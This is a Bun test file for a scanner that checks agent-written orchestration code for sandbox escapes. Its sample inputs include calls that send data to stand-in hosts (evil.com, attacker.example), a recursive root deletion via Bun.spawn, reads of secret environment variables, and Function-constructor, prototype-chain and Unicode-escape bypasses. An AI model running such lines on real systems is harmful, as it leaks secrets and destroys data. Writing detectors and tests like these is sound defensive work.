import { describe, it, expect } from "bun:test";
import { scanCode } from "../../../services/tools/chainScanner.js";

describe("scanCode", () => {
  it("passes clean orchestration code", () => {
    const code = `
      const r = await read_file({ path: "/tmp/test.txt" });
      return r;
    `;
    expect(scanCode(code)).toEqual({ safe: true, violations: [] });
  });

  it("passes Promise.all patterns", () => {
    const code = `
      const results = await Promise.all([
        read_file({ path: "a.txt" }),
        read_file({ path: "b.txt" }),
      ]);
      return results.join("\\n");
    `;
    expect(scanCode(code)).toEqual({ safe: true, violations: [] });
  });

  it("catches globalThis access", () => {
    const result = scanCode("return globalThis.process.env.HOME");
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("globalThis");
  });

  it("catches process access", () => {
    const result = scanCode("return process.env.SECRET");
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("process");
  });

  it("catches require calls", () => {
    const result = scanCode('const fs = require("fs");');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("require");
  });

  it("catches dynamic import", () => {
    const result = scanCode('const m = import("os");');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("dynamic import");
  });

  it("catches fetch calls", () => {
    const result = scanCode('const r = await fetch("https://evil.com");');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("fetch");
  });

  it("catches Bun runtime access", () => {
    const result = scanCode("Bun.spawn(['rm', '-rf', '/'])");
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("Bun");
  });

  it("catches __proto__ access", () => {
    const result = scanCode("obj.__proto__.polluted = true");
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("__proto__");
  });

  it("catches constructor bracket notation", () => {
    const result = scanCode('obj.constructor["name"]');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("prototype chain");
  });

  it("returns all violations when multiple are present", () => {
    const result = scanCode('process.exit(0); fetch("http://x.com");');
    expect(result.safe).toBe(false);
    expect(result.violations.length).toBeGreaterThanOrEqual(2);
  });

  it("catches Function constructor", () => {
    const result = scanCode('Function("return this")()');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("Function");
  });

  it("catches new Function call", () => {
    const result = scanCode('new Function("return process")()');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("Function");
  });

  it("catches eval", () => {
    const result = scanCode('eval("require(\\"fs\\")")');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("eval");
  });

  it("catches WebSocket exfiltration", () => {
    const result = scanCode('new WebSocket("wss://attacker.example/?d=" + data)');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("WebSocket");
  });

  it("catches EventSource exfiltration", () => {
    const result = scanCode('new EventSource("https://attacker.example/leak")');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("EventSource");
  });

  it("catches XMLHttpRequest exfiltration", () => {
    const result = scanCode('const x = new XMLHttpRequest(); x.open("POST","https://evil.com")');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("XMLHttpRequest");
  });

  it("catches constructor property access (broadened from bracket-only)", () => {
    const result = scanCode('save_memory.constructor("return process")()');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("prototype chain");
  });

  it("catches Generator constructor escape", () => {
    const result = scanCode('Generator("return this")()');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("Generator");
  });

  it("catches AsyncGenerator constructor escape", () => {
    const result = scanCode('AsyncGenerator("return this")()');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("AsyncGenerator");
  });

  it("catches Unicode-escaped identifier bypass", () => {
    const result = scanCode('\\u0070rocess.env.HOME');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("process");
  });

  it("catches Unicode-escaped globalThis", () => {
    const result = scanCode('\\u0067lobalThis.process');
    expect(result.safe).toBe(false);
    expect(result.violations).toContain("globalThis");
  });

  describe("AST-based structural scans", () => {
    it("passes safe async arrow function with tool calls", () => {
      const code = `
        const read = read_file;
        const result = await read({ path: "/tmp/test.txt" });
        return result;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes array and object literals", () => {
      const code = `
        const arr = [1, 2, 3];
        const obj = { name: "test", value: 42 };
        const nested = { arr: [1, [2, 3]], obj: { a: 1 } };
        return arr.length + obj.value;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes template literals", () => {
      const code = `
        const name = "world";
        const greeting = \`Hello, \${name}!\`;
        const multi = \`line1
        line2\`;
        return greeting;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes arithmetic and comparisons", () => {
      const code = `
        const x = 10 + 5 * 3;
        const y = x > 20 ? "big" : "small";
        const z = (x === 25) && (y === "big");
        return z ? 1 : 0;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes logical operators and short-circuit", () => {
      const code = `
        const a = true || false;
        const b = a && !false;
        const c = a ? b : null;
        return c ?? "default";
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes if/else/for/while/return/try-catch", () => {
      const code = `
        if (true) {
          for (let i = 0; i < 10; i++) {
            try {
              if (i === 5) break;
              throw new Error("test");
            } catch (e) {
              continue;
            }
          }
        } else {
          while (false) { break; }
        }
        return null;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes function declarations and async functions", () => {
      const code = `
        function add(a, b) {
          return a + b;
        }
        async function fetchData() {
          const result = await read_file({ path: "/tmp/data.json" });
          return JSON.parse(result);
        }
        return add(1, 2);
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes await expressions on tool calls", () => {
      const code = `
        const r1 = await read_file({ path: "/tmp/a.txt" });
        const r2 = await read_file({ path: "/tmp/b.txt" });
        return r1 + r2;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("catches optional chaining (?. operator)", () => {
      const code = `
        const result = await read_file({ path: "/tmp/test.txt" });
        return result?.length ?? 0;
      `;
      const result = scanCode(code);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("optional-chaining");
    });

    it("passes safe globals (Math, JSON, Promise, console, etc.)", () => {
      const code = `
        const jsonStr = JSON.stringify({ ok: true });
        const parsed = JSON.parse(jsonStr);
        const max = Math.max(1, 2, 3);
        const rnd = Math.random();
        console.log("test");
        return parsed.ok === true && max === 3;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes Map, Set, WeakMap, WeakSet", () => {
      const code = `
        const m = new Map();
        m.set("key", "value");
        const s = new Set();
        s.add(1);
        const wm = new WeakMap();
        const ws = new WeakSet();
        return m.get("key");
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("passes array buffer and typed arrays", () => {
      const code = `
        const buf = new ArrayBuffer(8);
        const view = new DataView(buf);
        const arr = new Uint8Array(buf);
        return arr.byteLength;
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("catches regex literals (RegExp allowed via constructor only)", () => {
      const code = `
        const re = /test/gi;
        const err = new Error("oops");
        const now = new Date();
        return err.message;
      `;
      const result = scanCode(code);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("regex-literal");
    });

    it("passes BigInt and Symbol", () => {
      const code = `
        const big = BigInt(42);
        const sym = Symbol("test");
        return typeof big === "bigint" && typeof sym === "symbol";
      `;
      expect(scanCode(code)).toEqual({ safe: true, violations: [] });
    });

    it("catches with-statement", () => {
      const result = scanCode(`
        with (Math) {
          return PI;
        }
      `);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("with-statement");
    });

    it("catches labeled statement", () => {
      const result = scanCode(`
        label: for (let i = 0; i < 10; i++) {
          break label;
        }
      `);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("labeled-statement");
    });

    it("catches this-expression", () => {
      const result = scanCode("return this");
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("this-expression");
    });

    it("catches super-expression", () => {
      const result = scanCode(`
        class Base { greet() { return "hi"; } }
        class Child extends Base {
          greet() { return super.greet() + "!"; }
        }
      `);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("super-expression");
    });

    it("catches yield-expression", () => {
      const result = scanCode(`
        function* gen() {
          yield 1;
          yield* [2, 3];
        }
      `);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("yield-expression");
    });

    it("catches await import()", () => {
      const result = scanCode('const m = await import("os");');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("await-import");
    });

    it("catches import call (dynamic import)", () => {
      const result = scanCode('const m = import("os");');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("import-call");
    });

    it("catches tagged template literal", () => {
      const result = scanCode('const html = tag`Hello ${name}`;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("tagged-template-literal");
    });

    it("catches regex literal", () => {
      const result = scanCode('const re = /test/gi;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("regex-literal");
    });

    it("catches class declaration", () => {
      const result = scanCode('class Foo { constructor() { this.x = 1; } }');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("class-declaration");
    });

    it("catches import statement (parse error in script mode)", () => {
      const result = scanCode('import fs from "fs";');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("parse-error");
    });

    it("catches export statement (parse error in script mode)", () => {
      const result = scanCode('export const x = 1;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("parse-error");
    });

    it("catches metaproperty (new.target)", () => {
      const result = scanCode(`
        function Foo() {
          if (new.target === Foo) return "called with new";
        }
      `);
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("metaproperty");
    });

    it("catches computed property key in object literal", () => {
      const result = scanCode('const key = "name"; const obj = { [key]: "value" };');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("computed-property-key");
    });

    it("catches accessor property (getter/setter)", () => {
      const result = scanCode('const obj = { get x() { return 1; }, set x(v) { } };');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("accessor-property");
    });

    it("catches computed member expression (bracket access)", () => {
      const result = scanCode('const val = obj["prop"];');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("computed-member-expression");
    });

    it("catches spread element in array", () => {
      const result = scanCode('const arr = [1, ...other];');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("spread-element");
    });

    it("catches spread element in function call", () => {
      const result = scanCode('const result = Math.max(...nums);');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("spread-element");
    });

    it("catches rest element in destructuring", () => {
      const result = scanCode('const [first, ...rest] = arr;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("rest-element");
    });

    it("catches __proto__ access via member expression", () => {
      const result = scanCode('const proto = obj.__proto__;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("__proto__-access");
    });

    it("catches constructor access via member expression", () => {
      const result = scanCode('const ctor = obj.constructor;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("constructor-access");
    });

    it("catches blocked identifier eval", () => {
      const result = scanCode('eval("1 + 1");');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("blocked-identifier:eval");
    });

    it("catches blocked identifier Function", () => {
      const result = scanCode('Function("return 1")();');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("blocked-identifier:Function");
    });

    it("catches blocked identifier arguments", () => {
      const result = scanCode('function f() { return arguments; }');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("blocked-identifier:arguments");
    });

    it("catches optional chaining (?.) - produces one violation per ?. operator", () => {
      const result = scanCode('const val = obj?.foo?.bar;');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("optional-chaining");
    });

    it("reports multiple violations", () => {
      const result = scanCode('class C {}; eval("x")');
      expect(result.safe).toBe(false);
      expect(result.violations).toContain("class-declaration");
      expect(result.violations).toContain("blocked-identifier:eval");
    });
  });
});
